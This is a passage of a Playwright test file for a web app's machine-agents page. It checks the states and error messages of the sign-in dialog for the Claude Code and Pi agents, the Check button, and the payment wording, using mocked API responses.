    await expect(dialog(page).getByText("Starting sign-in…")).toBeVisible();
    await page.keyboard.press("Escape");
    await expect(dialog(page)).toHaveCount(0);
    release();
    // It answered after nobody was waiting for it: it is cancelled, and the dialog stays closed.
    await expect.poll(() => w.createdAttempts.length).toBe(1);
    await expect.poll(() => w.cancels).toEqual(w.createdAttempts);
    await expect(dialog(page)).toHaveCount(0);
  });

  test("an expired sign-in offers Start again", async ({ page }) => {
    const w = world({ script: script({ reads: ["expired"] }) });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("The sign-in expired.")).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Start again" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-expired", [], { windowOnly: true });
  });

  test("Cancel sign-in calls cancel and closes; Escape does the same; focus returns to the row", async ({ page }) => {
    const w = world();
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await dialog(page).getByRole("button", { name: "Cancel sign-in" }).click();
    await expect(dialog(page)).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(1);
    // The setup was made (the person asked to sign in), so the row now has Check; focus is on it.
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toBeFocused();
    // Escape is the same thing: Check needs the person, so it becomes the dialog again.
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await expect(dialog(page).getByText("Closing this cancels the sign-in."))
      .toBeVisible();
    await page.keyboard.press("Escape");
    await expect(dialog(page)).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(2);
  });

  test("a sign-in that cannot start says so and can be tried again", async ({ page }) => {
    const w = world({ components: [] });
    await open(page, w);
    // No component reported: there is no Sign in to press, so nothing starts.
    await expect(
      row(page, "claude").getByRole("button", { name: "Sign in", exact: true }),
    ).toHaveCount(0);
    await expect(page.getByRole("button", { name: "Sign in", exact: true }))
      .toHaveCount(0);
    expect(w.createdAttempts).toEqual([]);
  });
});

test("a signed-in agent names the account it is signed in as", async ({ page }) => {
  const accountId = "00000000-0000-4000-8000-0000000000d1";
  const organizations: (string | undefined)[] = [];
  await page.route("**/v1/model-provider-accounts**", (route) => {
    organizations.push(route.request().headers()["bakery-organization-id"]);
    return route.fulfill({
      contentType: "application/json",
      body: JSON.stringify({
        items: [{
          id: accountId,
          provider: "anthropic",
          ownerPrincipalId: "00000000-0000-4000-8000-0000000000d2",
          kind: "subscription",
          plan: "Max",
          billingRoute: "subscription",
          displayIdentity: "a***@example.com",
          verifiedAt: "2026-11-14T00:00:00.000Z",
          authState: "signed_in",
          lastCheckedAt: "2026-11-14T00:00:00.000Z",
          quotaSource: null,
          quotaRemaining: null,
          quotaObservedAt: null,
        }],
        nextCursor: null,
      }),
    });
  });
  await open(
    page,
    world({
      bindings: [
        binding({
          lastCheckedAt: "2026-11-14T00:00:00.000Z",
          modelProviderAccountId: accountId,
        }),
      ],
    }),
  );
  await expect(row(page, "claude")).toContainText(
    "Uses the subscription signed in on this machine. Signed in as a***@example.com.",
  );
  expect(organizations).toContain(MOCK_ORGANIZATION_ID);
  await shot(page, "machine-agents-signed-in-as");
});

test.describe("how a new sign-in is paid for", () => {
  test("Pi is signed in under a way of paying it accepts", async ({ page }) => {
    const w = world({
      capabilities: ["git", "pi"],
      components: ["harness.pi"],
      bindings: [],
    });
    await open(page, w);
    const sentence = "Pi is paid per use by its model provider.";
    await expect(row(page, "pi")).toContainText(sentence);
    await expect(banner(page)).toContainText(
      "Sign in so this machine can take Pi work.",
    );
    await expect(banner(page)).not.toContainText("subscription");
    await expect(page.getByText("Paying with an API key is not available yet."))
      .toHaveCount(0);
    expect(w.createdBindings).toHaveLength(0);
    await shot(page, "machine-agents-pi-per-use");
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page)).toContainText(sentence);
    await shot(page, "machine-agents-pi-per-use-dialog", [], {
      windowOnly: true,
    });
    await expect.poll(() => w.createdBindings).toMatchObject([
      { componentKey: "harness.pi", billingRoute: "api_metered" },
    ]);
  });

  test("Claude Code says nothing about paying per use", async ({ page }) => {
    await open(page, world());
    await expect(row(page, "claude")).toBeVisible();
    await expect(page.getByText("paid per use")).toHaveCount(0);
    await expect(page.getByText("Paying with an API key is not available yet."))
      .toBeVisible();
  });
});

test.describe("the dialog while it starts", () => {
  test("says it is starting until the server has answered", async ({ page }) => {
    const w = world();
    await open(page, w);
    // The server is slow to answer the sign-in: hold the response.
    let release: () => void = () => undefined;
    const held = new Promise<void>((resolve) => (release = resolve));
    await page.route("**/auth-attempts", async (route) => {
      if (route.request().method() === "POST") await held;
      await route.fallback();
    });
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Starting sign-in…")).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Cancel sign-in" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-starting", [], {
      windowOnly: true,
    });
    release();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
  });
});

test.describe("Check", () => {
  const ready = () => [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })];

  test("a check that finds the agent signed in changes nothing and opens no dialog", async ({ page }) => {
    const w = world({
      bindings: ready(),
      script: script({ reads: ["completed"] }),
    });
    await open(page, w);
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect.poll(() => w.createdAttempts.length).toBe(1);
    await expect(dialog(page)).toHaveCount(0);
    await expect(row(page, "claude").getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toBeEnabled();
  });

  test("a check that needs the person becomes the sign-in dialog", async ({ page }) => {
    const w = world({
      bindings: ready(),
      script: script({ reads: ["challenge_issued"] }),
    });
    await open(page, w);
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect(dialog(page)).toBeVisible();
    await expect(dialog(page)).toContainText(
      "Sign in to Claude Code on fixture-host",
    );
  });

  test("a check that could not run says so under the row", async ({ page }) => {
    const w = world({
      bindings: ready(),
      script: script({ reads: ["failed"] }),
    });
    await open(page, w);
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect(row(page, "claude")).toContainText(
      "Bakery could not check this. Try again in a moment.",
    );
    await expect(dialog(page)).toHaveCount(0);
  });
});

test.describe("an account that belongs to another person", () => {
  async function refuseAsNotYours(page: Page) {
    await page.route("**/auth-attempts", async (route) => {
      if (route.request().method() !== "POST") return await route.fallback();
      await route.fulfill({
        status: 403,
        contentType: "application/problem+json",
        body: JSON.stringify({
          type: "https://bakery.example/problems/forbidden",
          title: "Forbidden",
          status: 403,
          code: "AUTH_FORBIDDEN",
          reason: "account_not_yours",
          retryable: false,
          detail: "You do not have access.",
          requestId: "00000000-0000-4000-8000-00000000f003",
          traceId: "00000000000000000000000000000003",
        }),
      });
    });
  }

  test("signing in names the refusal in plain words", async ({ page }) => {
    const w = world({});
    await open(page, w);
    await refuseAsNotYours(page);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page)).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(dialog(page)).not.toContainText(
      "Sign-in did not work. Try again.",
    );
  });

  test("a sign-in the machine finished with another person's account names it", async ({ page }) => {
    const w = world({
      script: script({
        reads: ["failed"],
        failedResult: { reason: "account_not_yours" },
      }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page)).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(dialog(page)).not.toContainText(
      "Sign-in did not work. Try again.",
    );
    await expect(dialog(page).getByRole("button", { name: "Try again" }))
      .toBeVisible();
    await still(page, "signin-refused");
  });

  test("a check the machine finished with another person's account names it under the row", async ({ page }) => {
    const w = world({
      bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
      script: script({
        reads: ["failed"],
        failedResult: { reason: "account_not_yours" },
      }),
    });
    await open(page, w);
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect(row(page, "claude")).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(row(page, "claude")).not.toContainText(
      "Bakery could not check this. Try again in a moment.",
    );
    await expect(dialog(page)).toHaveCount(0);
    await still(page, "check-refused");
  });

  test("a check names the refusal under the row", async ({ page }) => {
    const w = world({
      bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
    });
    await open(page, w);
    await refuseAsNotYours(page);
    await row(page, "claude").getByRole("button", { name: "Check" }).click();
    await expect(row(page, "claude")).toContainText(
      "This account belongs to another person. Sign in with an account of your own.",
    );
    await expect(row(page, "claude")).not.toContainText(
      "Bakery could not check this. Try again in a moment.",
    );
    await expect(dialog(page)).toHaveCount(0);
  });
});

test.describe("a sign-in another person superseded", () => {
  test("the dialog says why mine stopped and offers to start again", async ({ page }) => {
    const w = world({
      script: script({
        reads: ["challenge_issued"],
      }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    w.script = script({
      reads: ["canceled"],
      canceledResult: { reason: "superseded_by_account_owner" },
    });
    await expect(dialog(page)).toContainText(
      "Another person started a sign-in for this account, so yours was stopped. Start again if you still need it.",
      { timeout: 15_000 },
    );
    await expect(dialog(page).getByRole("button", { name: "Start again" }))
      .toBeVisible();
    await still(page, "signin-superseded");
  });
});

test.describe("arriving from the wizard", () => {
  test("the machine page opens the sign-in for the agent in the address, once", async ({ page }) => {
    const w = world({ script: script({ reads: ["challenge_issued"] }) });
    await open(page, w, `/machines/${MACHINE_ID}?signIn=claude`);
    await expect(dialog(page)).toBeVisible();
    await expect(dialog(page)).toContainText(
      "Sign in to Claude Code on fixture-host",
    );
    // The address has done its job: its search is gone, so a reload cannot start another sign-in.
    await expect(page).toHaveURL(new RegExp(`/machines/${MACHINE_ID}$`));
    await dialog(page).getByRole("button", { name: "Cancel sign-in" }).click();
    await expect(dialog(page)).toHaveCount(0);
    // Closing it does not open it again, nor does a reload.
    await page.waitForTimeout(500);
    await expect(dialog(page)).toHaveCount(0);
    await page.reload();
    await expect(row(page, "claude")).toBeVisible();
    await page.waitForTimeout(500);
    await expect(dialog(page)).toHaveCount(0);
    expect(w.createdAttempts.length).toBe(1);
  });

  test("an agent that is already signed in is not asked to sign in again", async ({ page }) => {
    const w = world({
      bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
    });
    await open(page, w, `/machines/${MACHINE_ID}?signIn=claude`);
    await expect(row(page, "claude")).toBeVisible();
    await page.waitForTimeout(300);
    await expect(dialog(page)).toHaveCount(0);
    expect(w.createdAttempts).toEqual([]);
  });
});
